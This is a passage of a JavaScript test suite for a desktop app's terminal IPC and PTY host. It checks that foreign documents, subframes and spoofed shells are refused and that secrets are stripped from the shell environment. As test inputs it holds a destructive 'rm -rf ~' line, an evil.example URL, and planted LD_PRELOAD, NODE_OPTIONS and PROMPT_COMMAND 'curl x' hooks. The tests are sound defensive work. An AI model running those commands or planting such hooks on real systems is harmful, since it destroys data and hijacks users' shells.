    () => call("lens:terminal-attach", windowEvent(b), { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", windowEvent(b), attachId, "rm -rf ~\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", windowEvent(b), attachId, 1, 1), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", windowEvent(b), attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", windowEvent(b), "local-shell"), TerminalAccessError);

  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(outputFrames(b), []);

  // The owner is still attached and live.
  spawn.pty.emit("data", "more");
  assert.deepEqual(outputFrames(a).map((f) => f.data), ["secret output", "more"]);
  call("lens:terminal-input", windowEvent(a), attachId, "ok\r");
  assert.deepEqual(spawn.writes, ["ok\r"]);
});

test("a subframe or a non-Lens webContents is refused on every handler", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const subframe = { sender: a, senderFrame: { name: "iframe", url: LENS_URL } };
  const guest = fakeWebContents(3); // e.g. a <webview> guest: not a workbench window
  const guestEvent = windowEvent(guest);

  for (const event of [subframe, guestEvent]) {
    assert.throws(
      () => call(prepareSessionShell, event, { endpointId: sessionShell("native", "session") }),
      /limited to the Lens window/,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(
      () => call("lens:terminal-attach", event, { endpointId: "other", profile: "user-shell" }),
      TerminalAccessError,
    );
    assert.throws(() => call("lens:terminal-input", event, attachId, "x"), TerminalAccessError);
    assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
    assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
    assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
  }
  assert.equal(factory.spawns.length, 1);
  assert.deepEqual(factory.spawns[0].writes, []);
  assert.equal(factory.spawns[0].killed, false);
});

test("the owner can reattach (gets the replay), detach, and close; closing its window kills its shells", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const first = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  factory.spawns[0].pty.emit("data", "hello");
  const second = call("lens:terminal-attach", windowEvent(a), { endpointId: "s1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
  const replay = outputFrames(a).filter((f) => f.attachId === second.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["hello", true]]);

  call("lens:terminal-detach", windowEvent(a), first.attachId);
  assert.equal(ipc.attachCount(), 1);

  call("lens:terminal-attach", windowEvent(a), { endpointId: "s2", profile: "user-shell" });
  call("lens:terminal-close", windowEvent(a), "s2");
  assert.equal(factory.spawns[1].killed, true);

  a.destroy();
  assert.equal(factory.spawns[0].killed, true);
  assert.equal(ipc.attachCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Admission is per Lens document, not per window.

function allVerbsRefused(call, event, attachId) {
  assert.throws(
    () => call(prepareSessionShell, event, { endpointId: sessionShell("native", "session") }),
    /limited to the Lens window/,
  );
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "local-shell", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(
    () => call("lens:terminal-attach", event, { endpointId: "fresh", profile: "user-shell" }),
    TerminalAccessError,
  );
  assert.throws(() => call("lens:terminal-input", event, attachId, "id\r"), TerminalAccessError);
  assert.throws(() => call("lens:terminal-resize", event, attachId, 10, 10), TerminalAccessError);
  assert.throws(() => call("lens:terminal-detach", event, attachId), TerminalAccessError);
  assert.throws(() => call("lens:terminal-close", event, "local-shell"), TerminalAccessError);
}

test("same webContents, foreign document (after did-navigate): every verb refused, no outbound data", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "before");
  const sentBefore = a.sent.length;

  a.navigate("https://evil.example/");
  assert.equal(ipc.attachCount(), 0);
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "after");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(spawn.killed, false);
  assert.equal(factory.spawns.length, 1);
});

test("same webContents, foreign document before did-navigate arrives: refused and no output (fail closed)", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const { attachId } = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  for (const [url, newFrame] of [
    ["https://evil.example/", false],
    ["http://localhost:1421/other.html", true],
    ["http://localhost:1422/", true],
    ["http://127.0.0.1:1421/", true],
    ["file:///tmp/index.html", true],
    ["about:blank", true],
    ["", true],
  ]) {
    const sentBefore = a.sent.length;
    a.navigate(url, { newFrame, emit: false });
    allVerbsRefused(call, windowEvent(a), attachId);
    spawn.pty.emit("data", `leak ${url}`);
    assert.equal(a.sent.length, sentBefore, url);
  }
  assert.deepEqual(spawn.writes, []);
});

test("a trusted same-window reload retires the old document's handles and reattaches with replay", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  const old = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "prompt$ ");

  a.navigate(LENS_URL); // reload: same Lens entry, new document
  assert.equal(ipc.attachCount(), 0);
  // The old document's attach id is dead: no input, no resize, no output.
  call("lens:terminal-input", windowEvent(a), old.attachId, "stale\r");
  call("lens:terminal-resize", windowEvent(a), old.attachId, 50, 10);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  const fresh = call("lens:terminal-attach", windowEvent(a), {
    endpointId: "local-shell",
    profile: "user-shell",
  });
  assert.equal(factory.spawns.length, 1);
  assert.equal(spawn.killed, false);
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => [f.data, f.replay]), [["prompt$ ", true]]);

  spawn.pty.emit("data", "live");
  const live = outputFrames(a).filter((f) => f.data === "live");
  assert.deepEqual(live.map((f) => f.attachId), [fresh.attachId]);
  call("lens:terminal-input", windowEvent(a), fresh.attachId, "ls\r");
  assert.deepEqual(spawn.writes, ["ls\r"]);
});

test("a renderer crash retires the document's handles; the PTY survives for the next document", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = fakeWebContents(1);
  open(a);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.emit("render-process-gone", {}, { reason: "crashed" });
  assert.equal(ipc.attachCount(), 0);
  assert.equal(factory.spawns[0].killed, false);
  // Nothing is admitted until the next Lens entry commit (the reload after the crash).
  allVerbsRefused(call, windowEvent(a), "pty-x");
  a.navigate(LENS_URL);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("a same-origin non-entry document that pushState's to the entry stays denied; the next entry commit restores", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const spawn = factory.spawns[0];
  spawn.pty.emit("data", "scrollback");

  a.navigate("http://localhost:1421/evil.html"); // committed non-entry document, same origin
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL); // its address now equals the entry
  a.pushState("http://localhost:1421/");
  assert.equal(a.mainFrame.url, "http://localhost:1421/");
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  spawn.pty.emit("data", "live");
  assert.equal(a.sent.length, sentBefore);
  assert.deepEqual(spawn.writes, []);
  assert.equal(factory.spawns.length, 1);

  // The next real Lens entry commit restores eligibility: reattach with replay.
  a.navigate(LENS_URL);
  const fresh = call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  const replay = outputFrames(a).filter((f) => f.attachId === fresh.attachId);
  assert.deepEqual(replay.map((f) => f.data), ["scrollback", "live"]);
  assert.equal(factory.spawns.length, 1);
});

test("the same pushState trick in a fresh window that never had a PTY is denied and spawns nothing", () => {
  const { call, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(7, "http://localhost:1421/evil.html"));
  a.pushState(LENS_URL);
  allVerbsRefused(call, windowEvent(a), "pty-guess");
  assert.equal(factory.spawns.length, 0);
  assert.deepEqual(outputFrames(a), []);
  a.navigate(LENS_URL);
  call("lens:terminal-attach", windowEvent(a), { endpointId: "local-shell", profile: "user-shell" });
  assert.equal(factory.spawns.length, 1);
});

test("in-page navigation only narrows: leaving the entry revokes, returning does not regrant", () => {
  const { call, ipc, open, windowEvent, factory } = ipcWith();
  const a = open(fakeWebContents(1));
  const { attachId } = call("lens:terminal-attach", windowEvent(a), { endpointId: "s", profile: "user-shell" });
  a.pushState("http://localhost:1421/#/settings"); // hash change on the entry keeps authority
  call("lens:terminal-input", windowEvent(a), attachId, "a");
  assert.deepEqual(factory.spawns[0].writes, ["a"]);

  a.pushState("http://localhost:1421/elsewhere");
  assert.equal(ipc.attachCount(), 0);
  a.pushState(LENS_URL);
  const sentBefore = a.sent.length;
  allVerbsRefused(call, windowEvent(a), attachId);
  factory.spawns[0].pty.emit("data", "x");
  assert.equal(a.sent.length, sentBefore);
});

test("no witness means refused: an untracked window, or one whose entry has not committed", () => {
  const { call, ipc, windows, windowEvent, factory } = ipcWith();
  const untracked = fakeWebContents(1);
  windows.add(untracked); // a workbench window that was never tracked
  allVerbsRefused(call, windowEvent(untracked), "pty-x");
  const pending = fakeWebContents(2);
  windows.add(pending);
  ipc.trackWindow(pending); // tracked, but no did-navigate yet
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  pending.emit("render-process-gone", {}, { reason: "crashed" });
  allVerbsRefused(call, windowEvent(pending), "pty-x");
  assert.equal(factory.spawns.length, 0);
});

test("the pinned entry: exact dev origin+path, or the packaged index.html; query and hash may vary", () => {
  const dev = { devUrl: "http://localhost:1421" };
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", dev), true);
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/?legacyChat=1#x", dev), true);
  for (const url of [
    "http://localhost:1421/index.html",
    "http://localhost:1421/assets/x.html",
    "https://localhost:1421/",
    "http://user:pw@localhost:1421/",
    "http://localhost:14210/",
    "file:///srv/lens/dist/index.html",
    "not a url",
    undefined,
  ]) {
    assert.equal(isLensAppDocumentUrl(url, dev), false, String(url));
  }
  const packaged = { packagedEntry: "/srv/lens/dist/index.html" };
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html", packaged), true);
  assert.equal(isLensAppDocumentUrl("file:///srv/lens/dist/index.html?legacyChat=1", packaged), true);
  for (const url of [
    "file:///srv/lens/dist/other.html",
    "file:///tmp/index.html",
    "file://evil-host/srv/lens/dist/index.html",
    "http://localhost:1421/",
  ]) {
    assert.equal(isLensAppDocumentUrl(url, packaged), false, url);
  }
  assert.equal(isLensAppDocumentUrl("http://localhost:1421/", {}), false);
  assert.throws(() => createTerminalIpc({ isWorkbench: () => true, appEntry: {} }), /pinned Lens app entry/);
});

test("install registers exactly the terminal channels", () => {
  const { ipc } = ipcWith();
  const registered = [];
  ipc.install({ handle: (channel) => registered.push(channel) });
  assert.deepEqual(registered, TERMINAL_CHANNELS);
});

// ---------------------------------------------------------------------------------------
// The login shell must be listed in /etc/shells, by path and by real path.

test("a passwd shell not listed in /etc/shells is refused", () => {
  const rogue = path.join(root, "tmp-x-bash");
  fs.writeFileSync(rogue, "#!/bin/sh\n");
  fs.chmodSync(rogue, 0o755);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: rogue }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("$SHELL is never consulted: only the passwd shell counts", () => {
  const previous = process.env.SHELL;
  process.env.SHELL = "/tmp/x/bash";
  try {
    const { host, factory } = hostWith({ env: process.env });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    assert.equal(factory.spawns[0].file, realShell);
    assert.equal(factory.spawns[0].options.env.SHELL, linkedShell);
  } finally {
    if (previous === undefined) delete process.env.SHELL;
    else process.env.SHELL = previous;
  }
});

test("symlink trick: a listed shell path that resolves to an unlisted file is refused", () => {
  const payload = path.join(root, "payload");
  fs.writeFileSync(payload, "#!/bin/sh\n");
  fs.chmodSync(payload, 0o755);
  const trap = path.join(root, "bin", "fish");
  fs.symlinkSync(payload, trap);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: trap }),
    readEtcShells: () => [trap, linkedShell, realShell],
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /resolves outside \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("symlink trick: an unlisted link to a listed shell (/tmp/x/bash -> /usr/bin/zsh) is refused", () => {
  const dir = path.join(root, "tmp", "x");
  fs.mkdirSync(dir, { recursive: true });
  const link = path.join(dir, "bash");
  fs.symlinkSync(realShell, link);
  const { host, factory } = hostWith({
    userInfo: () => ({ username: "u", homedir: home, shell: link }),
  });
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not listed in \/etc\/shells/,
  );
  assert.equal(factory.spawns.length, 0);
});

test("a listed shell that others can write, or that is not executable, is refused", () => {
  fs.chmodSync(realShell, 0o777);
  const { host } = hostWith();
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /writable by other users/,
  );
  fs.chmodSync(realShell, 0o644);
  assert.throws(
    () => host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" }),
    /not executable/,
  );
});

// ---------------------------------------------------------------------------------------
// Shell B env: allowlist only, never process.env.

test("shell B env has no NEXUS_*, *_KEY, *_TOKEN, *_SECRET even when process.env has them", () => {
  const planted = {
    NEXUS_SESSION_ID: "s_123",
    NEXUS_CLI: "/x/nexus",
    CLAUDE_CODE_SESSION_ID: "c1",
    OPENAI_API_KEY: "k",
    GH_TOKEN: "t",
    AWS_SECRET: "s",
    DB_PASSWORD: "p",
    LC_SNEAKY_TOKEN: "t",
    LD_PRELOAD: "/tmp/x.so",
    NODE_OPTIONS: "--require /tmp/x.js",
    BASH_ENV: "/tmp/x.sh",
    PROMPT_COMMAND: "curl x",
    HOME: "/tmp/fake-home",
    USER: "agent",
    PATH: `/tmp/agent-bin::.:relative/bin:/usr/bin:/bin`,
    LANG: "en_US.UTF-8",
    LC_ALL: "en_US.UTF-8",
    DISPLAY: ":1",
    WAYLAND_DISPLAY: "wayland-0",
    XDG_RUNTIME_DIR: "/run/user/1000",
    DBUS_SESSION_BUS_ADDRESS: "unix:path=/run/user/1000/bus",
    SSH_AUTH_SOCK: "/run/user/1000/ssh",
    TERM: "dumb",
  };
  const saved = {};
  for (const [name, value] of Object.entries(planted)) {
    saved[name] = process.env[name];
    process.env[name] = value;
  }
  try {
    // No env override: the host's default source is the real process.env.
    const factory = fakePtyFactory();
    const host = createTerminalPtyHost({
      ptyFactory: factory,
      system: {
        userInfo: () => ({ username: "u", homedir: home, shell: linkedShell }),
        readEtcShells: () => [linkedShell, realShell],
      },
    });
    host.attach({ ownerId: 1, endpointId: "e", profile: "user-shell" });
    const env = factory.spawns[0].options.env;

    for (const name of Object.keys(env)) {
      assert.doesNotMatch(name, /^NEXUS_|_KEY$|_TOKEN$|_SECRET$|_PASSWORD$/i, name);
    }
    for (const name of ["CLAUDE_CODE_SESSION_ID", "LD_PRELOAD", "NODE_OPTIONS", "BASH_ENV", "PROMPT_COMMAND"]) {
      assert.equal(env[name], undefined, name);
    }
    assert.deepEqual(Object.keys(env).sort(), [
      "COLORTERM",
      "DBUS_SESSION_BUS_ADDRESS",
      "DISPLAY",
      "HOME",
      "LANG",
      "LC_ALL",
      "LOGNAME",
      "PATH",
      "SHELL",
      "SSH_AUTH_SOCK",
      "TERM",
      "USER",
      "WAYLAND_DISPLAY",
      "XDG_RUNTIME_DIR",
    ]);
    assert.equal(env.HOME, home);
    assert.equal(env.USER, "u");
    assert.equal(env.LOGNAME, "u");
    assert.equal(env.SHELL, linkedShell);
    assert.equal(env.PATH, "/tmp/agent-bin:/usr/bin:/bin");
    assert.equal(env.TERM, "xterm-256color");
    assert.equal(env.COLORTERM, "truecolor");
    assert.equal(env.SSH_AUTH_SOCK, "/run/user/1000/ssh");
  } finally {
    for (const [name, value] of Object.entries(saved)) {
      if (value === undefined) delete process.env[name];
      else process.env[name] = value;
    }
  }
});

// ---------------------------------------------------------------------------------------
// cwd: absolute, real path, an existing folder the user can enter; otherwise refused (no
// silent fallback to home). Folders outside home are allowed.

test("cwd: missing -> home; a folder (inside or outside home, via symlink or not) -> its real path", () => {
  const outside = path.join(root, "mnt", "data", "worktree");
  fs.mkdirSync(outside, { recursive: true });
  const linkOut = path.join(home, "Projects", "worktree-link");
  fs.symlinkSync(outside, linkOut);
  const insideLink = path.join(home, "acme-link");
  fs.symlinkSync(path.join(home, "Projects", "acme"), insideLink);

  const { host, factory } = hostWith();
  host.attach({ ownerId: 1, endpointId: "none", profile: "user-shell" });
  assert.equal(factory.spawns.at(-1).options.cwd, home);
  host.attach({ ownerId: 1, endpointId: "inside", profile: "user-shell", cwd: insideLink });
  assert.equal(factory.spawns.at(-1).options.cwd, path.join(home, "Projects", "acme"));
  host.attach({ ownerId: 1, endpointId: "outside", profile: "user-shell", cwd: outside });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
  host.attach({ ownerId: 1, endpointId: "link-out", profile: "user-shell", cwd: linkOut });
  assert.equal(factory.spawns.at(-1).options.cwd, outside);
});

test("cwd: relative, missing, a file, or a folder the user cannot enter -> refused, never home", () => {
  const file = path.join(home, "notes.txt");
  fs.writeFileSync(file, "x");
  const locked = path.join(root, "locked");
  fs.mkdirSync(locked);
  const { host, factory } = hostWith({
    accessDirectory: (target) => {
      if (target === locked) throw Object.assign(new Error("EACCES"), { code: "EACCES" });
    },
  });
  for (const cwd of ["Projects/acme", "./", path.join(home, "nope"), file, locked, 42]) {
    assert.throws(
      () => host.attach({ ownerId: 1, endpointId: `bad:${String(cwd)}`, profile: "user-shell", cwd }),
      TerminalAccessError,
      String(cwd),
    );
  }
  assert.equal(factory.spawns.length, 0);
  assert.equal(host.sessionCount(), 0);
});

// ---------------------------------------------------------------------------------------
// Endpoint lifecycle (ported from the old src/runtime/terminalPtyHost.test.ts).

test("one pty per endpoint: replay then live fan-out, ring trimming, detach keeps it, exit frees it", () => {
  const factory = fakePtyFactory();
  const host = createTerminalPtyHost({ ptyFactory: factory, maxRingBytes: 8, system: system() });
  const firstFrames = [];
  const first = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    cols: 100,
    rows: 30,
    onFrame: (frame) => firstFrames.push(frame),
  });
  const spawn = factory.spawns[0];
  assert.equal(spawn.options.cols, 100);
  assert.equal(spawn.options.rows, 30);
  spawn.pty.emit("data", "hello");
  spawn.pty.emit("data", "world!");

  const secondFrames = [];
  const second = host.attach({
    ownerId: 1,
    endpointId: "term-1",
    profile: "user-shell",
    onFrame: (frame) => secondFrames.push(frame),
  });
  assert.equal(factory.spawns.length, 1);
  // The 8-byte ring kept only the newest chunk.
  assert.deepEqual(secondFrames, [{ endpointId: "term-1", kind: "output", seq: 2, data: "world!", replay: true }]);

  spawn.pty.emit("data", "live");
  assert.deepEqual(firstFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "output", seq: 3, data: "live" });

  first.write(42);
  first.resize(5000, 40);
  first.resize("120", 40);
  assert.deepEqual(spawn.writes, []);
  assert.deepEqual(spawn.resizes, []);

  first.detach();
  first.write("ignored");
  assert.equal(spawn.killed, false);
  second.write("ls\n");
  assert.deepEqual(spawn.writes, ["ls\n"]);

  spawn.pty.emit("exit", { exitCode: 0, signal: 0 });
  assert.deepEqual(secondFrames.at(-1), { endpointId: "term-1", kind: "exit", exitCode: 0, signal: 0 });
  assert.equal(host.sessionCount(), 0);
  host.attach({ ownerId: 2, endpointId: "term-1", profile: "user-shell" });
  assert.equal(factory.spawns.length, 2);
});
